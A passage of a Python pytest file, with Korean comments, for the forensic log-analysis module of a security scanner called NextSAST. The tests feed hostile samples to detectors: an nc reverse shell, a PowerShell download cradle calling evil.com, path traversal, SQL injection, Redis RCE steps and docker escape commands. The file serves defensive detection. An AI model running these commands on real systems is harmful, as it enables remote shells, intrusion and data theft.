"""tests/test_forensic.py — NextSAST v7.1 포렌식 모듈 테스트"""
import json, os, platform, sqlite3, tempfile
import pytest, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

PLATFORM = platform.system().lower()

@pytest.fixture
def tmp_dir(tmp_path):
    return str(tmp_path)

@pytest.fixture
def os_col(tmp_path):
    from forensic.collectors.os_log_collector import OSLogCollector
    return OSLogCollector(
        db_path=str(tmp_path/"os.db"),
        output_dir=str(tmp_path/"out"),
    )

@pytest.fixture
def br_col(tmp_path):
    from forensic.collectors.browser_collector import BrowserCollector
    return BrowserCollector(
        db_path=str(tmp_path/"browser.db"),
        output_dir=str(tmp_path/"out"),
    )

@pytest.fixture
def sol_col(tmp_path):
    from forensic.collectors.solution_log_collector import SolutionLogCollector
    return SolutionLogCollector(
        db_path=str(tmp_path/"solution.db"),
        output_dir=str(tmp_path/"out"),
    )

@pytest.fixture
def engine(tmp_path):
    from forensic import ForensicEngine
    return ForensicEngine(base_dir=str(tmp_path/"forensic"))

# ══ ForensicEngine 테스트 ═════════════════════════════════════════════════════
class TestForensicEngine:
    def test_init(self, engine):
        assert engine is not None

    def test_stats_structure(self, engine):
        s = engine.stats()
        assert "os" in s
        assert "browser" in s
        assert "solution" in s

    def test_get_all_critical_structure(self, engine):
        r = engine.get_all_critical(hours=1)
        assert "os_findings" in r
        assert "browser_suspicious" in r
        assert "solution_critical" in r
        assert "sensitive_cookies" in r

    def test_collect_os_only(self, engine):
        r = engine.collect_all(incremental=False, collectors=["os"])
        assert "os" in r["results"]
        assert "browser" not in r["results"]

    def test_collect_solution_only(self, engine):
        r = engine.collect_all(incremental=False, collectors=["solution"])
        assert "solution" in r["results"]

    def test_session_id_format(self, engine):
        r = engine.collect_all(incremental=True, collectors=["os"])
        assert r["session_id"].startswith("FORENSIC-")

# ══ OSLogCollector 테스트 ════════════════════════════════════════════════════
class TestOSLogCollector:
    def test_init(self, os_col):
        assert os_col is not None
        assert os_col.platform in ("windows","linux","darwin")

    def test_db_tables(self, os_col):
        conn = sqlite3.connect(os_col.db_path)
        tables = [r[0] for r in conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
        conn.close()
        assert "os_log_items" in tables
        assert "incremental_state" in tables
        assert "collection_sessions" in tables

    def test_security_keywords_structure(self, os_col):
        kw = os_col.SECURITY_KEYWORDS
        assert "CRITICAL" in kw
        assert "HIGH" in kw
        assert "MEDIUM" in kw
        assert len(kw["CRITICAL"]) >= 10

    def test_analyze_lines_critical(self, os_col):
        lines = [
            "sudo su - root executed\n",
            "nc -e /bin/bash 1.2.3.4 4444\n",
        ]
        findings, kw = os_col._analyze_lines(lines, "test.log")
        assert len(findings) >= 1
        assert any(f["severity"] == "CRITICAL" for f in findings)

    def test_analyze_lines_high(self, os_col):
        lines = ["Failed password for invalid user admin from 1.2.3.4 port 22\n"]
        findings, kw = os_col._analyze_lines(lines, "auth.log")
        assert len(findings) >= 1
        sev = [f["severity"] for f in findings]
        assert "HIGH" in sev or "CRITICAL" in sev

    def test_collect_log_file(self, os_col, tmp_path):
        logfile = tmp_path / "test.log"
        logfile.write_text(
            "normal line\n"
            "Failed password for root from 1.2.3.4 port 22\n"
            "normal line 2\n"
        )
        i, n, f = os_col._collect_single_file(str(logfile), "test", False)
        assert i >= 1
        assert f >= 1  # 탐지 발견

    def test_incremental_no_change(self, os_col, tmp_path):
        logfile = tmp_path / "inc.log"
        logfile.write_text("initial content\n")
        # 첫 번째 수집
        os_col._collect_single_file(str(logfile), "test", False)
        # 두 번째 수집 (변경 없음)
        i, n, f = os_col._collect_single_file(str(logfile), "test", True)
        assert n == 0  # 신규 없음

    def test_incremental_with_change(self, os_col, tmp_path):
        logfile = tmp_path / "inc2.log"
        logfile.write_text("initial line\n")
        os_col._collect_single_file(str(logfile), "test", False)
        # 파일에 내용 추가
        with open(str(logfile), "a") as f:
            f.write("new line added\nFailed password for root\n")
        import time; time.sleep(0.01)
        # 파일 mtime 강제 업데이트
        os.utime(str(logfile), None)
        i, n, f = os_col._collect_single_file(str(logfile), "test", True)
        assert n >= 1  # 신규 있음

    def test_collect_all_linux(self, os_col):
        if PLATFORM != "linux":
            pytest.skip("Linux 전용")
        result = os_col.collect_all(incremental=False)
        assert "files_scanned" in result
        assert "findings" in result
        assert result.get("files_scanned", 0) >= 0

    def test_stats_structure(self, os_col):
        s = os_col.stats()
        assert "total_items" in s
        assert "platform" in s
        assert "by_severity" in s

# ══ BrowserCollector 테스트 ══════════════════════════════════════════════════
class TestBrowserCollector:
    def test_init(self, br_col):
        assert br_col is not None

    def test_db_tables(self, br_col):
        conn = sqlite3.connect(br_col.db_path)
        tables = [r[0] for r in conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
        conn.close()
        for t in ["browser_items","browser_history","browser_cookies",
                  "browser_downloads","incremental_state"]:
            assert t in tables

    def test_browser_profiles_count(self):
        from forensic.collectors.browser_collector import BROWSER_PROFILES
        assert len(BROWSER_PROFILES) >= 7
        required = {"chrome","edge","firefox","safari","brave","whale","opera"}
        for b in required:
            assert b in BROWSER_PROFILES

    def test_suspicious_url_patterns(self):
        from forensic.collectors.browser_collector import SUSPICIOUS_URL_PATTERNS
        assert len(SUSPICIOUS_URL_PATTERNS) >= 15

    def test_check_url_ngrok(self, br_col):
        sev, t, d = br_col._check_url("https://abc123.ngrok.io/upload")
        assert sev == "CRITICAL"

    def test_check_url_pastebin(self, br_col):
        sev, t, d = br_col._check_url("https://pastebin.com/raw/abcdef")
        assert sev == "HIGH"

    def test_check_url_tor(self, br_col):
        sev, t, d = br_col._check_url("http://3g2upl4pq6kufc4m.onion/")
        assert sev == "CRITICAL"

    def test_check_url_normal(self, br_col):
        sev, t, d = br_col._check_url("https://www.google.com/search?q=hello")
        assert sev == "INFO"

    def test_chrome_time_convert(self, br_col):
        # Chrome 시간: 마이크로초 (1601년 기준)
        # 임의값으로 변환 테스트
        result = br_col._chrome_time_to_iso(13_300_000_000_000_000, "chrome")
        assert result != ""

    def test_chrome_time_zero(self, br_col):
        result = br_col._chrome_time_to_iso(0, "chrome")
        assert result == ""

    def test_sensitive_sites_detection(self, br_col):
        from forensic.collectors.browser_collector import SENSITIVE_SITES
        assert "bank" in SENSITIVE_SITES
        assert "gov.kr" in SENSITIVE_SITES
        assert "paypal" in SENSITIVE_SITES

    def test_collect_all_no_crash(self, br_col):
        # 브라우저 없는 환경에서도 크래시 없이 완료
        result = br_col.collect_all(incremental=True)
        assert "browsers_found" in result
        assert result["browsers_found"] >= 0

    def test_stats_structure(self, br_col):
        s = br_col.stats()
        assert "history_total" in s
        assert "cookies_total" in s
        assert "downloads_total" in s

    def test_find_profiles_nonexistent(self, br_col):
        profile = {"Default": "", "profiles": ["Default"]}
        result = br_col._find_profiles("/nonexistent/path", profile)
        assert result == []

# ══ SolutionLogCollector 테스트 ═══════════════════════════════════════════════
class TestSolutionLogCollector:
    def test_init(self, sol_col):
        assert sol_col is not None

    def test_db_tables(self, sol_col):
        conn = sqlite3.connect(sol_col.db_path)
        tables = [r[0] for r in conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table'").fetchall()]
        conn.close()
        for t in ["solution_items","solution_findings","incremental_state"]:
            assert t in tables

    def test_catalog_count(self):
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        assert len(SOLUTION_CATALOG) >= 20

    def test_catalog_categories(self):
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        cats = {s["category"] for s in SOLUTION_CATALOG}
        required = {"av_edr","waf","web_server","database","container","auth"}
        for c in required:
            assert c in cats, f"카테고리 누락: {c}"

    def test_catalog_korean_solutions(self):
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        ids = {s["id"] for s in SOLUTION_CATALOG}
        assert "ahnlab_v3" in ids
        assert "estsecurity_alyac" in ids
        assert "egov_framework" in ids

    def test_apache_pattern_detection(self, sol_col, tmp_path):
        log = tmp_path / "apache.log"
        log.write_text(
            '1.2.3.4 - - [01/Jan/2026] "GET /../../../etc/passwd HTTP/1.1" 403 0\n'
            '5.6.7.8 - - [01/Jan/2026] "GET /?q=UNION+SELECT HTTP/1.1" 200 0\n'
        )
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        apache = next(s for s in SOLUTION_CATALOG if s["id"] == "apache")
        with open(str(log)) as f:
            lines = f.readlines()
        findings = sol_col._analyze_patterns(
            lines, apache["patterns"], str(log),
            "apache", "Apache", "web_server"
        )
        assert len(findings) >= 2
        assert any(f["severity"] == "CRITICAL" for f in findings)

    def test_redis_rce_pattern(self, sol_col, tmp_path):
        log = tmp_path / "redis.log"
        log.write_text(
            "123:M 14 Mar * config set dir /tmp\n"
            "123:M 14 Mar * config set dbfilename evil.php\n"
            "123:M 14 Mar * SLAVEOF 1.2.3.4 6379\n"
        )
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        redis = next(s for s in SOLUTION_CATALOG if s["id"] == "redis")
        with open(str(log)) as f:
            lines = f.readlines()
        findings = sol_col._analyze_patterns(
            lines, redis["patterns"], str(log),
            "redis", "Redis", "database"
        )
        assert len(findings) >= 2
        assert all(f["severity"] == "CRITICAL" for f in findings)

    def test_ssh_bruteforce_pattern(self, sol_col, tmp_path):
        log = tmp_path / "auth.log"
        log.write_text(
            "Mar 14 sshd: Failed password for root from 1.2.3.4 port 22\n"
            "Mar 14 sshd: Failed password for root from 1.2.3.4 port 23\n"
            "Mar 14 sshd: Failed password for root from 1.2.3.4 port 24\n"
        )
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        ssh = next(s for s in SOLUTION_CATALOG if s["id"] == "openssh")
        with open(str(log)) as f:
            lines = f.readlines()
        findings = sol_col._analyze_patterns(
            lines, ssh["patterns"], str(log),
            "openssh", "OpenSSH", "auth"
        )
        assert len(findings) >= 3
        assert any(f["severity"] in ("HIGH","CRITICAL") for f in findings)

    def test_docker_escape_pattern(self, sol_col, tmp_path):
        log = tmp_path / "docker.log"
        log.write_text(
            'docker run --privileged -v /:/host ubuntu bash\n'
            'docker run --pid=host ubuntu\n'
            'docker run -v /var/run/docker.sock:/var/run/docker.sock\n'
        )
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        docker = next(s for s in SOLUTION_CATALOG if s["id"] == "docker")
        with open(str(log)) as f:
            lines = f.readlines()
        findings = sol_col._analyze_patterns(
            lines, docker["patterns"], str(log),
            "docker", "Docker", "container"
        )
        assert len(findings) >= 2
        assert any(f["severity"] == "CRITICAL" for f in findings)

    def test_modsecurity_waf_detection(self, sol_col, tmp_path):
        log = tmp_path / "modsec.log"
        log.write_text(
            "[14/Mar/2026:09:00:00] ModSecurity: Warning. SQL Injection Attack Detected\n"
            "[14/Mar/2026:09:01:00] blocked request - id 942100\n"
        )
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        modsec = next(s for s in SOLUTION_CATALOG if s["id"] == "modsecurity")
        with open(str(log)) as f:
            lines = f.readlines()
        findings = sol_col._analyze_patterns(
            lines, modsec["patterns"], str(log),
            "modsecurity", "ModSecurity", "waf"
        )
        assert len(findings) >= 1

    def test_collect_file_incremental(self, sol_col, tmp_path):
        log = tmp_path / "app.log"
        log.write_text("normal line\n")
        i, n, f = sol_col._collect_file("test","Test","web_server",str(log),{},False)
        assert i == 1
        # 내용 추가 후 증분 수집
        import time; time.sleep(0.01)
        with open(str(log), "a") as fl:
            fl.write("new error line\n")
        os.utime(str(log), None)
        i2, n2, f2 = sol_col._collect_file("test","Test","web_server",str(log),{},True)
        assert n2 >= 1

    def test_stats_structure(self, sol_col):
        s = sol_col.stats()
        assert "total_findings" in s
        assert "critical" in s
        assert "catalog_size" in s
        assert s["catalog_size"] >= 20

    def test_priority_filter(self, sol_col, tmp_path):
        """우선순위 1 솔루션만 수집"""
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        p1 = [s for s in SOLUTION_CATALOG if s.get("priority",3) == 1]
        assert len(p1) >= 10


# ══ 분석기 테스트 ═════════════════════════════════════════════════════════════
class TestTimelineAnalyzer:

    @pytest.fixture
    def setup_db(self, tmp_path):
        import sqlite3
        db = str(tmp_path / "forensic_solution.db")
        conn = sqlite3.connect(db)
        conn.execute("""CREATE TABLE solution_findings (
            id INTEGER PRIMARY KEY, solution_id TEXT, solution_name TEXT,
            category TEXT, source_path TEXT, line_no INTEGER,
            severity TEXT, pattern TEXT, matched TEXT, context TEXT,
            collected_at TEXT)""")
        samples = [
            ("openssh","OpenSSH","auth","CRITICAL",
             "Failed password for root from 185.220.101.1 port 22",
             "2026-03-14T02:00:00"),
            ("openssh","OpenSSH","auth","CRITICAL",
             "Accepted publickey for root from 10.0.0.5","2026-03-14T02:01:00"),
            ("apache","Apache HTTP Server","web_server","CRITICAL",
             "GET /../../../etc/passwd HTTP 403","2026-03-14T02:05:00"),
            ("redis","Redis","database","CRITICAL",
             "FLUSHALL called by 185.220.101.1","2026-03-14T02:10:00"),
            ("docker","Docker Daemon","container","CRITICAL",
             "--privileged container started","2026-03-14T02:15:00"),
        ]
        for sol_id, sol_name, cat, sev, ctx, ts in samples:
            conn.execute(
                "INSERT INTO solution_findings "
                "(solution_id,solution_name,category,severity,context,collected_at) "
                "VALUES (?,?,?,?,?,?)",
                (sol_id, sol_name, cat, sev, ctx, ts)
            )
        conn.commit()
        conn.close()
        return str(tmp_path)

    def test_build_timeline(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999, min_severity="HIGH")
        assert len(events) >= 4

    def test_events_sorted(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        for i in range(1, len(events)):
            assert events[i].timestamp >= events[i-1].timestamp

    def test_mitre_mapping(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        mapped = [e for e in events if e.mitre_tactic]
        assert len(mapped) >= 1

    def test_mitre_ssh_brute(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        tactic, tech, name = a._map_mitre("Failed password for root from 1.2.3.4")
        assert tactic == "Credential Access"
        assert tech == "T1110"

    def test_mitre_sql_injection(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        tactic, tech, name = a._map_mitre("UNION SELECT id,pass FROM users")
        assert tactic == "Initial Access"

    def test_attack_scenario(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        scenarios = a.analyze_attack_scenario(events)
        assert isinstance(scenarios, list)

    def test_export_json(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        import json
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        j = a.export_json(events)
        data = json.loads(j)
        assert isinstance(data, list)

    def test_export_csv(self, setup_db):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        csv_str = a.export_csv(events)
        assert "timestamp" in csv_str
        assert "severity" in csv_str

    def test_html_timeline(self, setup_db, tmp_path):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=setup_db)
        events = a.build_timeline(hours=9999)
        scenarios = a.analyze_attack_scenario(events)
        out = str(tmp_path / "timeline.html")
        result = a.generate_html_timeline(events, scenarios, out)
        assert os.path.exists(out)
        assert os.path.getsize(out) > 1000

    def test_mitre_tactics_catalog(self):
        from forensic.analyzers import MITRE_TACTICS
        assert len(MITRE_TACTICS) >= 15
        tactics = {t["tactic"] for t in MITRE_TACTICS}
        required = {"Initial Access","Execution","Persistence",
                    "Credential Access","Exfiltration","Impact"}
        for t in required:
            assert t in tactics


class TestLogPatternAnalyzer:

    @pytest.fixture
    def setup_db(self, tmp_path):
        import sqlite3
        db = str(tmp_path / "forensic_solution.db")
        conn = sqlite3.connect(db)
        conn.execute("""CREATE TABLE solution_findings (
            id INTEGER PRIMARY KEY, solution_id TEXT, solution_name TEXT,
            category TEXT, severity TEXT, pattern TEXT, matched TEXT,
            context TEXT, collected_at TEXT)""")
        for i in range(20):
            conn.execute(
                "INSERT INTO solution_findings "
                "(solution_id,solution_name,category,severity,pattern,context,collected_at) "
                "VALUES (?,?,?,?,?,?,datetime('now'))",
                ("openssh","OpenSSH","auth","HIGH",
                 "Failed password",
                 f"Failed password for root from 185.220.101.{i%5+1} port 22")
            )
        # 새벽 2시 이벤트
        conn.execute(
            "INSERT INTO solution_findings "
            "(solution_id,solution_name,category,severity,context,collected_at) "
            "VALUES (?,?,?,?,?,?)",
            ("apache","Apache","web_server","HIGH",
             "GET /admin HTTP 200","2026-03-14T02:30:00")
        )
        conn.commit()
        conn.close()
        return str(tmp_path)

    def test_brute_force_detection(self, setup_db):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=setup_db)
        results = a.detect_brute_force(threshold=3)
        assert len(results) >= 1
        assert results[0]["attempts"] >= 3

    def test_brute_force_ip_extraction(self, setup_db):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=setup_db)
        results = a.detect_brute_force(threshold=1)
        ips = {r["ip"] for r in results}
        assert len(ips) >= 1
        # 185.220.101.x 형태여야 함
        assert any(ip.startswith("185.") for ip in ips)

    def test_off_hours_detection(self, setup_db):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=setup_db)
        results = a.detect_off_hours_access(work_start=9, work_end=18)
        # 새벽 2시 이벤트가 탐지되어야 함
        assert len(results) >= 1
        assert results[0]["period"] in ("야간", "주말")

    def test_web_payloads(self, setup_db):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=setup_db)
        stats = a.analyze_web_attack_payloads()
        assert isinstance(stats, dict)
        expected_keys = {"sql_injection","xss","rce","lfi","log4shell"}
        for k in expected_keys:
            assert k in stats

    def test_full_analysis(self, setup_db):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=setup_db)
        result = a.run_full_analysis()
        assert "brute_force" in result
        assert "off_hours" in result
        assert "scan_tools" in result
        assert "web_payloads" in result
        assert "exfiltration" in result
        assert "lateral_movement" in result


# ══ 파서 테스트 ═══════════════════════════════════════════════════════════════
class TestParsers:

    def test_evtx_parser_init(self):
        from forensic.parsers import EVTXParser
        ep = EVTXParser()
        assert ep is not None

    def test_security_event_ids(self):
        from forensic.parsers import SECURITY_EVENT_IDS
        assert len(SECURITY_EVENT_IDS) >= 30
        # 주요 이벤트 ID 존재 여부
        for eid in [4624,4625,4688,4104,1102]:
            assert eid in SECURITY_EVENT_IDS

    def test_evtx_event_classification(self):
        from forensic.parsers import SECURITY_EVENT_IDS
        assert SECURITY_EVENT_IDS[4625]["severity"] == "HIGH"  # 로그인 실패
        assert SECURITY_EVENT_IDS[1102]["severity"] == "CRITICAL"  # 로그 삭제
        assert SECURITY_EVENT_IDS[4104]["severity"] == "HIGH"   # PS 스크립트

    def test_evtx_xml_parse(self):
        from forensic.parsers import EVTXParser
        ep = EVTXParser()
        xml = """<Event>
  <System>
    <EventID>4625</EventID>
    <TimeCreated SystemTime="2026-03-14T09:00:00.000Z"/>
    <Channel>Security</Channel>
    <Computer>WORKSTATION01</Computer>
  </System>
  <EventData>
    <Data Name="TargetUserName">administrator</Data>
    <Data Name="LogonType">3</Data>
    <Data Name="FailureReason">Unknown</Data>
  </EventData>
</Event>"""
        event = ep._parse_event_xml(xml)
        assert event is not None
        assert event["event_id"] == 4625
        assert event["severity"] in ("HIGH", "CRITICAL")
        assert event["computer"] == "WORKSTATION01"

    def test_evtx_ps_detection(self):
        from forensic.parsers import EVTXParser
        ep = EVTXParser()
        # PowerShell 위험 키워드 탐지
        findings = ep._analyze_event_data(4104, {
            "ScriptBlockText":
            "IEX (New-Object Net.WebClient).DownloadString('http://evil.com/ps.ps1')"
        })
        assert findings.get("severity") == "CRITICAL"
        assert "IEX" in findings.get("keyword","")

    def test_evtx_process_detection(self):
        from forensic.parsers import EVTXParser
        ep = EVTXParser()
        findings = ep._analyze_event_data(4688, {
            "NewProcessName": r"C:\Windows\System32\powershell.exe",
            "CommandLine": "powershell.exe -enc SGVsbG8=",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
        })
        assert findings.get("severity") == "CRITICAL"

    def test_registry_parser_init(self):
        from forensic.parsers import RegistryParser
        rp = RegistryParser()
        assert rp is not None

    def test_security_registry_keys(self):
        from forensic.parsers import SECURITY_REGISTRY_KEYS
        assert len(SECURITY_REGISTRY_KEYS) >= 8
        # Run 키 존재
        run_keys = [k for k in SECURITY_REGISTRY_KEYS
                    if "Run" in k and "CurrentVersion" in k]
        assert len(run_keys) >= 2

    def test_pcap_parser_init(self):
        from forensic.parsers import PCAPParser
        pp = PCAPParser()
        assert pp is not None

    def test_sqlite_parser_init(self):
        from forensic.parsers import SQLiteCacheParser
        sc = SQLiteCacheParser()
        assert len(sc.SENSITIVE_PATTERNS) >= 7

    def test_sqlite_ssn_detection(self, tmp_path):
        import sqlite3
        from forensic.parsers import SQLiteCacheParser
        db = str(tmp_path / "test.db")
        conn = sqlite3.connect(db)
        conn.execute("CREATE TABLE data (key TEXT, value TEXT)")
        conn.execute("INSERT INTO data VALUES ('ssn', '901231-1234567')")
        conn.commit()
        conn.close()
        sc = SQLiteCacheParser()
        result = sc.analyze_sqlite_db(db)
        assert result["total_findings"] >= 1
        assert any(f["pattern"] == "주민등록번호" for f in result["findings"])
        assert any(f["severity"] == "CRITICAL" for f in result["findings"])

    def test_sqlite_credit_card_detection(self, tmp_path):
        import sqlite3
        from forensic.parsers import SQLiteCacheParser
        db = str(tmp_path / "test2.db")
        conn = sqlite3.connect(db)
        conn.execute("CREATE TABLE form (name TEXT, value TEXT)")
        conn.execute("INSERT INTO form VALUES ('card', '4532015112830366')")
        conn.commit()
        conn.close()
        sc = SQLiteCacheParser()
        result = sc.analyze_sqlite_db(db)
        card_findings = [f for f in result["findings"]
                         if f["pattern"] == "신용카드"]
        assert len(card_findings) >= 1

    def test_sqlite_api_key_detection(self, tmp_path):
        import sqlite3
        from forensic.parsers import SQLiteCacheParser
        db = str(tmp_path / "test3.db")
        conn = sqlite3.connect(db)
        conn.execute("CREATE TABLE settings (key TEXT, value TEXT)")
        conn.execute("INSERT INTO settings VALUES ('api_key', 'ghp_1234567890abcdefghij1234567890ab')")
        conn.commit()
        conn.close()
        sc = SQLiteCacheParser()
        result = sc.analyze_sqlite_db(db)
        assert result["total_findings"] >= 1

    def test_sqlite_nonexistent_file(self):
        from forensic.parsers import SQLiteCacheParser
        sc = SQLiteCacheParser()
        result = sc.analyze_sqlite_db("/nonexistent/path/db.sqlite")
        assert "error" in result


# ══ 에이전트 14~16 테스트 ════════════════════════════════════════════════════
class TestAgent14:

    def test_agent_init(self, tmp_path):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=str(tmp_path))
        assert a.AGENT_ID == "agent-14"
        assert a.AGENT_NAME == "Forensic Guard"

    def test_correlation_rules(self):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard()
        assert len(a.CORRELATION_RULES) >= 5
        patterns = {r["forensic_pattern"] for r in a.CORRELATION_RULES}
        assert "sql_injection" in patterns
        assert "brute_force_ssh" in patterns

    def test_forensic_pattern_check(self, tmp_path):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=str(tmp_path))
        result = a._check_forensic_pattern(
            "sql_injection",
            {},
            {"mitre_coverage": ["Initial Access", "Execution"]}
        )
        assert result is True  # Initial Access 포함

    def test_run_empty(self, tmp_path):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=str(tmp_path))
        result = a.run(findings=[], options={"collectors": []})
        assert "agent" in result
        assert result["agent"] == "agent-14"
        assert "agent_findings" in result

    def test_convert_brute_force(self, tmp_path):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=str(tmp_path))
        advanced = {
            "brute_force": [
                {"severity":"CRITICAL","description":"IP 1.2.3.4 20회",
                 "ip":"1.2.3.4","attempts":20,"is_tor":False}
            ],
            "scan_tools":[], "exfiltration":[], "lateral_movement":[],
        }
        findings = a._convert_to_findings(advanced)
        assert len(findings) >= 1
        assert findings[0]["rule_id"] == "FORENS-BRUTE-001"
        assert findings[0]["severity"] == "CRITICAL"


class TestAgent15:

    def test_agent_init(self):
        from agent_ext.agent15_cache_analyzer import Agent15CacheAnalyzer
        a = Agent15CacheAnalyzer()
        assert a.AGENT_ID == "agent-15"

    def test_malicious_temp_patterns(self):
        from agent_ext.agent15_cache_analyzer import MALICIOUS_TEMP_PATTERNS
        assert len(MALICIOUS_TEMP_PATTERNS) >= 7
        severities = {p[1] for p in MALICIOUS_TEMP_PATTERNS}
        assert "CRITICAL" in severities

    def test_scan_temp_empty(self, tmp_path):
        from agent_ext.agent15_cache_analyzer import Agent15CacheAnalyzer
        a = Agent15CacheAnalyzer()
        # 실행 오류 없이 완료되어야 함
        result = a.run(findings=[], options={})
        assert "agent" in result
        assert result["agent"] == "agent-15"

    def test_cache_paths_defined(self):
        from agent_ext.agent15_cache_analyzer import Agent15CacheAnalyzer
        a = Agent15CacheAnalyzer()
        import platform
        plat = platform.system().lower()
        assert plat in a.CACHE_PATHS

    def test_sensitive_url_patterns(self):
        from agent_ext.agent15_cache_analyzer import SENSITIVE_CACHED_URLS
        assert len(SENSITIVE_CACHED_URLS) >= 6
        patterns = [p[0] for p in SENSITIVE_CACHED_URLS]
        assert any("admin" in p for p in patterns)
        assert any("password" in p for p in patterns)


class TestAgent16:

    def test_agent_init(self):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        assert a.AGENT_ID == "agent-16"
        assert a.AGENT_NAME == "Threat Intel Fusion"

    def test_kr_priority_rules(self):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        assert len(a.KR_PRIORITY_RULES) >= 3

    def test_run_empty(self):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        result = a.run(findings=[], options={"offline": True})
        assert "agent" in result
        assert result["agent"] == "agent-16"
        assert "intel_summary" in result

    def test_cve_kev_empty(self):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        result = a._match_cve_kev([
            {"rule_id":"ULTRA-SQLI-001","tags":["cve-2021-44228"]}
        ])
        assert "matches" in result
        assert "kev_list" in result

    def test_kr_risk_score_boost(self):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        findings = [
            {"rule_id":"ULTRA-PII-KR-001","severity":"HIGH","cvss_base":7.5},
            {"rule_id":"ULTRA-SQLI-001","severity":"HIGH","cvss_base":9.8},
        ]
        kisa_alert = {"level":"심각","boost":1.35}
        result = a._apply_kr_risk(findings, kisa_alert, [])
        # KISA 심각 경보 시 위험도 상향 가능
        assert "boosted_count" in result
        assert "details" in result

    def test_16_agents_total(self):
        """에이전트 1~16 모두 존재 확인"""
        import os
        agent_files = []
        for d in ["agents", "agent_ext"]:
            for f in os.listdir(d):
                if f.startswith("agent") and f.endswith(".py"):
                    agent_files.append(f)
        # 최소 11개 에이전트 파일 존재 (A1~A5는 orchestrator에 통합)
        assert len(agent_files) >= 11, f"에이전트 파일: {agent_files}"


# ══ 알림·SARIF·IP차단 테스트 ═════════════════════════════════════════════════
class TestNotificationReporter:

    def test_init(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()
        assert nr is not None

    def test_build_summary(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()
        findings = [
            {"severity":"CRITICAL","rule_id":"TEST-001","context":"test"},
            {"severity":"HIGH","rule_id":"TEST-002","context":"test2"},
        ]
        s = nr._build_summary(findings, "test-source", {})
        assert s["critical"] == 1
        assert s["high"] == 1
        assert s["total"] == 2

    def test_build_text_body(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()
        findings = [{"severity":"CRITICAL","rule_id":"T-001","context":"msg"}]
        summary = nr._build_summary(findings, "test", {})
        text = nr._build_text_body(summary, findings)
        assert "NextSAST" in text
        assert "CRITICAL" in text
        assert "T-001" in text

    def test_build_html_body(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()
        findings = [{"severity":"CRITICAL","rule_id":"T-001","context":"msg"}]
        summary = nr._build_summary(findings, "test", {})
        html = nr._build_html_body(summary, findings)
        assert "NextSAST" in html
        assert "CRITICAL" in html
        assert "#ff3b5c" in html

    def test_notify_no_channels(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()  # 채널 설정 없음
        findings = [{"severity":"CRITICAL","rule_id":"T-001","context":"msg"}]
        result = nr.notify(findings)
        assert "sent" in result or "skipped" in result

    def test_notify_below_threshold(self):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter(config={"min_severity":"CRITICAL"})
        findings = [{"severity":"LOW","rule_id":"T-001","context":"msg"}]
        result = nr.notify(findings)
        assert result.get("skipped") is True

    def test_evidence_report(self, tmp_path):
        from forensic.reporters import NotificationReporter
        nr = NotificationReporter()
        findings = [
            {"severity":"CRITICAL","rule_id":"T-001",
             "context":"SQL injection detected",
             "law_refs":["개인정보보호법 제29조"],
